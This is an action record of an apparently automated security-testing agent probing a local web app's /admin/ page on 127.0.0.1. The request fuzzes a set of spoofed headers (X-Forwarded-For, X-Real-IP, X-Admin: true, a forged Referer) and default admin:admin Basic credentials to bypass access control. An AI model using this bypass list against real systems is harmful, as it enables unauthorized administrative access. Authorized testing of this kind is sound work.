# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试 /admin/ 是否依赖请求头/参数才渲染真实内容","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-body-size":900,"max-requests":10,"packet":"GET /admin/ HTTP/1.1\r\nHost: 127.0.0.1:33085\r\n{{params(h)}}\r\nUser-Agent: probe\r\nConnection: close\r\n\r\n","timeout":10,"variables":{"h":["X-Forwarded-For: 127.0.0.1","X-Real-IP: 127.0.0.1","X-Originating-IP: 127.0.0.1","X-Remote-Addr: 127.0.0.1","Referer: http://127.0.0.1:33085/login.php","X-Forwarded-For: 127.0.0.1\r\nX-Real-IP: 127.0.0.1","Client-IP: 127.0.0.1","X-Admin: true","X-Requested-With: XMLHttpRequest","Authorization: Basic YWRtaW46YWRtaW4="]}},"identifier":"admin_header_bypass"}
```

